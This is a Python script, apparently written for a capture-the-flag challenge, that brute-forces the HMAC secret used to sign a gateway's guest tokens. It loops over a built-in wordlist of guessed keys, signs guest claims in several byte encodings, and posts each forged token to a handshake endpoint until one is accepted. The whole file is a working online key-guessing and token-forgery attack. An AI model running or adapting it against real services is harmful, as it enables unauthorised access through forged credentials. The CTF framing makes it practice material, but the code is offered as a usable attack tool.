#!/usr/bin/env python3
"""Corrected HMAC key oracle: sign GUEST-shaped claims with candidate keys and check
whether handshake accepts (200). Avoids the typ=operator confound in earlier online tests."""
import sys, json, time, base64, hmac, hashlib
sys.path.insert(0, '/home/thinh/ctf/bypassctf/scratch/73')
import gw
from cryptography.hazmat.primitives.asymmetric import ec
from cryptography.hazmat.primitives import serialization

VOCAB = ["operator","operator1","operator123","operator42","operator42!","Operator123!","operator2026",
         "mykey42","opkey","opkey42","op-key","operator-key","operator_key","operatorkey",
         "operator-access","operator_access","operatoraccess","operator-secret","operator_secret",
         "blackbox","blackbox1","blackbox123","blackbox42","blackbox-operator","blackbox_operator",
         "northwind","northwind1","northwind123","telemetry","gateway","gw","access","accesskey",
         "access_key","access-key","secretkey","secret_key","supersecret","changeme","admin","admin123",
         "root","toor","op","ops","ops42","op42","operator1234","op123","operator!","Operator1",
         "operatorpass","operator-pass","operator_pass","oppass","op_pass","blackbox-gw",
         "blackbox-gw-1.4.2","blackbox:gw:v1","blackbox:gw:v2","gw/v2","j6fz%Q9S2YJC?x|u",
         "northwind-telemetry","northwind_telemetry","telemetry-operator","telemetry_operator",
         "incident","review","incident-review","incident_review","readonly","read-only","read_only",
         "legacy","archive","ga","oncall","noc","audit","sre","netops","secops","platform"]

def b64u(b): return base64.urlsafe_b64encode(b).rstrip(b'=').decode()

def mkpub():
    priv = ec.generate_private_key(ec.SECP256R1())
    return base64.b64encode(priv.public_key().public_bytes(
        serialization.Encoding.X962, serialization.PublicFormat.UncompressedPoint)).decode()

def main():
    now = int(time.time())
    claims = {"typ": "guest", "sub": "guest-63d8ba24", "iat": now}
    payload = json.dumps(claims, separators=(",", ":")).encode()
    pl = b64u(payload)
    msgs = {"bytes": payload, "b64": pl.encode(), "b64pad": base64.urlsafe_b64encode(payload),
            "spaces": json.dumps(claims).encode()}
    n = 0
    for k in VOCAB:
        kb = k.encode("latin1", "ignore")
        for vn, msg in msgs.items():
            sig = hmac.new(kb, msg, hashlib.sha256).digest()
            tok = pl + "." + b64u(sig)
            st, hd, body = gw.http_post_json("/api/transport/handshake",
                                             {"guest_token": tok, "client_pub": mkpub()})
            n += 1
            if st == 200:
                print("HIT!!", repr(k), vn, tok[:60], body[:120], flush=True)
                return
            time.sleep(0.7)
        if (VOCAB.index(k) + 1) % 10 == 0:
            print("progress", VOCAB.index(k) + 1, "/", len(VOCAB), "requests", n, flush=True)
    print("no hit; requests", n, flush=True)

if __name__ == '__main__':
    main()
